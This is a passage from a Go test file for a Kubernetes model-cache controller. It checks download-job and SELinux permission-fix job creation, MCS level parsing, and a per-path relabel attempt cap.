			// enhanceDownloadJob rejects the invalid MCS before the job is created (controller.go
			// calls it prior to Jobs.Create), so no download job is ever persisted.
			downloadJobs := &batchv1.JobList{}
			labelSelector := map[string]string{
				"model": modelName,
				"node":  nodeName,
			}
			Consistently(func() int {
				_ = k8sClient.List(ctx, downloadJobs, client.InNamespace(modelCacheNamespace), client.MatchingLabels(labelSelector))
				return len(downloadJobs.Items)
			}, time.Second*3, interval).Should(Equal(0),
				"No download job should be created when the namespace MCS annotation is invalid")

			isModelRootWritable = func() bool { return true }
		})

		It("Should launch permission fix job when a subdirectory carries non-shared MCS categories", func() {
			ctx, cancel := context.WithCancel(context.Background())
			DeferCleanup(cancel)

			fsMock = &mockFileSystem{
				subDirs: []os.DirEntry{},
			}
			fsHelper = fsMock
			isModelRootWritable = func() bool { return true }

			// Real temp dir with a readable subdirectory (mode 0750) so the permission scan passes
			// the os.ReadDir check and reaches the MCS-label gate.
			tmpDir, err := os.MkdirTemp("", "modelcache-mcs-*")
			Expect(err).NotTo(HaveOccurred())
			defer os.RemoveAll(tmpDir)
			Expect(os.Mkdir(filepath.Join(tmpDir, "model-categorized"), 0o750)).To(Succeed())
			savedModelsRoot := modelsRootFolder
			modelsRootFolder = tmpDir
			defer func() { modelsRootFolder = savedModelsRoot }()

			// Inject a categorized-label result without needing a real SELinux filesystem.
			savedMCS := folderHasNonSharedMCS
			folderHasNonSharedMCS = func(string) (bool, error) { return true, nil }
			defer func() { folderHasNonSharedMCS = savedMCS }()

			configMap := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{
					Name:      constants.InferenceServiceConfigMapName,
					Namespace: constants.KServeNamespace,
				},
				Data: configs,
			}
			Expect(k8sClient.Create(ctx, configMap)).NotTo(HaveOccurred())
			defer k8sClient.Delete(ctx, configMap)

			nodeName = "worker-mcs-categorized"
			node := &corev1.Node{
				ObjectMeta: metav1.ObjectMeta{
					Name:   nodeName,
					Labels: map[string]string{"node.kubernetes.io/instance-type": "gpu"},
				},
				Status: corev1.NodeStatus{
					Conditions: []corev1.NodeCondition{
						{Type: corev1.NodeReady, Status: corev1.ConditionTrue},
					},
				},
			}
			Expect(k8sClient.Create(ctx, node)).Should(Succeed())
			defer k8sClient.Delete(ctx, node)

			localModelNode := &v1alpha1.LocalModelNode{
				ObjectMeta: metav1.ObjectMeta{Name: nodeName},
				Spec: v1alpha1.LocalModelNodeSpec{
					LocalModels: []v1alpha1.LocalModelInfo{},
				},
			}
			Expect(k8sClient.Create(ctx, localModelNode)).Should(Succeed())
			defer k8sClient.Delete(ctx, localModelNode)

			jobs := &batchv1.JobList{}
			fixLabels := map[string]string{
				"fix-permissions": "true",
				"node":            nodeName,
			}
			Eventually(func() bool {
				err := k8sClient.List(ctx, jobs, client.InNamespace(modelCacheNamespace), client.MatchingLabels(fixLabels))
				return err == nil && len(jobs.Items) == 1
			}, 30*time.Second, interval).Should(BeTrue(),
				"Permission fix job should be created when a subdirectory carries MCS categories")

			isModelRootWritable = func() bool { return true }
		})

		It("Should not launch permission fix job when subdirectories are at the shared MCS level", func() {
			ctx, cancel := context.WithCancel(context.Background())
			DeferCleanup(cancel)

			fsMock.clear()
			fsHelper = fsMock
			isModelRootWritable = func() bool { return true }
			storageKey := v1alpha1.GetStorageKey(sourceModelUri)
			fsMock.mockModel(&MockFileInfo{name: storageKey, isDir: true})

			tmpDir, err := os.MkdirTemp("", "modelcache-mcs-shared-*")
			Expect(err).NotTo(HaveOccurred())
			defer os.RemoveAll(tmpDir)
			Expect(os.Mkdir(filepath.Join(tmpDir, "model-shared"), 0o750)).To(Succeed())
			savedModelsRoot := modelsRootFolder
			modelsRootFolder = tmpDir
			defer func() { modelsRootFolder = savedModelsRoot }()

			// Folder already at the shared level → no relabel needed.
			savedMCS := folderHasNonSharedMCS
			folderHasNonSharedMCS = func(string) (bool, error) { return false, nil }
			defer func() { folderHasNonSharedMCS = savedMCS }()

			configMap := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{
					Name:      constants.InferenceServiceConfigMapName,
					Namespace: constants.KServeNamespace,
				},
				Data: configs,
			}
			Expect(k8sClient.Create(ctx, configMap)).NotTo(HaveOccurred())
			defer k8sClient.Delete(ctx, configMap)

			clusterStorageContainer := &v1alpha1.ClusterStorageContainer{
				ObjectMeta: metav1.ObjectMeta{Name: "test-ocp-mcs-shared"},
				Spec:       clusterStorageContainerSpec,
			}
			Expect(k8sClient.Create(ctx, clusterStorageContainer)).Should(Succeed())
			defer k8sClient.Delete(ctx, clusterStorageContainer)

			nodeGroup := &v1alpha1.LocalModelNodeGroup{
				ObjectMeta: metav1.ObjectMeta{Name: "gpu"},
				Spec:       localModelNodeGroupSpec,
			}
			Expect(k8sClient.Create(ctx, nodeGroup)).Should(Succeed())
			defer k8sClient.Delete(ctx, nodeGroup)

			nodeName = "worker-mcs-shared"
			node := &corev1.Node{
				ObjectMeta: metav1.ObjectMeta{
					Name:   nodeName,
					Labels: map[string]string{"node.kubernetes.io/instance-type": "gpu"},
				},
				Status: corev1.NodeStatus{
					Conditions: []corev1.NodeCondition{
						{Type: corev1.NodeReady, Status: corev1.ConditionTrue},
					},
				},
			}
			Expect(k8sClient.Create(ctx, node)).Should(Succeed())
			defer k8sClient.Delete(ctx, node)

			localModelNode := &v1alpha1.LocalModelNode{
				ObjectMeta: metav1.ObjectMeta{Name: nodeName},
				Spec: v1alpha1.LocalModelNodeSpec{
					LocalModels: []v1alpha1.LocalModelInfo{
						{SourceModelUri: sourceModelUri, ModelName: modelName},
					},
				},
			}
			Expect(k8sClient.Create(ctx, localModelNode)).Should(Succeed())
			defer k8sClient.Delete(ctx, localModelNode)

			// Reconcile ran (download job appears), but no permission-fix job is created.
			downloadJobs := &batchv1.JobList{}
			Eventually(func() bool {
				err := k8sClient.List(ctx, downloadJobs, client.InNamespace(modelCacheNamespace),
					client.MatchingLabels(map[string]string{"model": modelName, "node": nodeName}))
				return err == nil && len(downloadJobs.Items) == 1
			}, timeout, interval).Should(BeTrue(), "Download job should be created")

			fixJobs := &batchv1.JobList{}
			fixErr := k8sClient.List(ctx, fixJobs, client.InNamespace(modelCacheNamespace),
				client.MatchingLabels(map[string]string{"fix-permissions": "true", "node": nodeName}))
			Expect(fixErr).ShouldNot(HaveOccurred())
			Expect(fixJobs.Items).To(BeEmpty(),
				"No permission fix job when subdirectories are already at the shared MCS level")
		})
	})

	Context("parseMCSLevel", func() {
		DescribeTable("extracts the MCS level from a full SELinux context",
			func(selinuxContext, expected string) {
				Expect(parseMCSLevel(selinuxContext)).To(Equal(expected))
			},
			// SplitN(":", 4) keeps the level (which itself contains a colon) intact.
			Entry("context with categories", "system_u:object_r:container_file_t:s0:c2,c28", "s0:c2,c28"),
			Entry("trailing null and newline trimmed", "system_u:object_r:container_file_t:s0:c2,c28\x00\n", "s0:c2,c28"),
			Entry("category-less context", "system_u:object_r:container_file_t:s0", "s0"),
			Entry("sensitivity range, no categories", "system_u:object_r:container_file_t:s0-s0", "s0-s0"),
			Entry("too few segments", "s0:c2,c28", ""),
			Entry("empty string", "", ""),
		)

		// folderHasNonSharedMCS treats a level as "categorized" when it still contains a colon.
		DescribeTable("categorized predicate (parsed level contains a colon)",
			func(selinuxContext string, hasCategories bool) {
				Expect(strings.Contains(parseMCSLevel(selinuxContext), ":")).To(Equal(hasCategories))
			},
			Entry("categorized level", "system_u:object_r:container_file_t:s0:c2,c28", true),
			Entry("shared level", "system_u:object_r:container_file_t:s0", false),
			Entry("range without categories", "system_u:object_r:container_file_t:s0-s0", false),
			Entry("unparseable context", "", false),
		)
	})

	Context("relabel attempt cap", func() {
		It("counts per path, enforces the cap, and resets when the folder is clean", func() {
			path := "/var/lib/kserve/models/attempt-cap-test"
			resetRelabelAttempts(path)
			defer resetRelabelAttempts(path)

			Expect(relabelAttemptCount(path)).To(Equal(0))

			// Simulate a folder that never reaches the shared level: each reconcile records an
			// attempt until the cap is reached.
			for i := 1; i <= maxRelabelAttempts; i++ {
				recordRelabelAttempt(path)
				Expect(relabelAttemptCount(path)).To(Equal(i))
			}
			Expect(relabelAttemptCount(path)).To(BeNumerically(">=", maxRelabelAttempts),
				"once at the cap the reconciler stops launching the privileged relabel job")

			// A folder that reaches the shared level clears its counter, so a later legitimate
			// re-download can be relabeled again.
			resetRelabelAttempts(path)
			Expect(relabelAttemptCount(path)).To(Equal(0))
		})

		It("tracks attempts independently per path", func() {
			a := "/var/lib/kserve/models/cap-a"
			b := "/var/lib/kserve/models/cap-b"
			resetRelabelAttempts(a)
			resetRelabelAttempts(b)
			defer resetRelabelAttempts(a)
			defer resetRelabelAttempts(b)

			recordRelabelAttempt(a)
			recordRelabelAttempt(a)
			recordRelabelAttempt(b)

			Expect(relabelAttemptCount(a)).To(Equal(2))
			Expect(relabelAttemptCount(b)).To(Equal(1))

			resetRelabelAttempts(a)
			Expect(relabelAttemptCount(a)).To(Equal(0))
			Expect(relabelAttemptCount(b)).To(Equal(1), "resetting one path must not affect another")
		})
	})
})
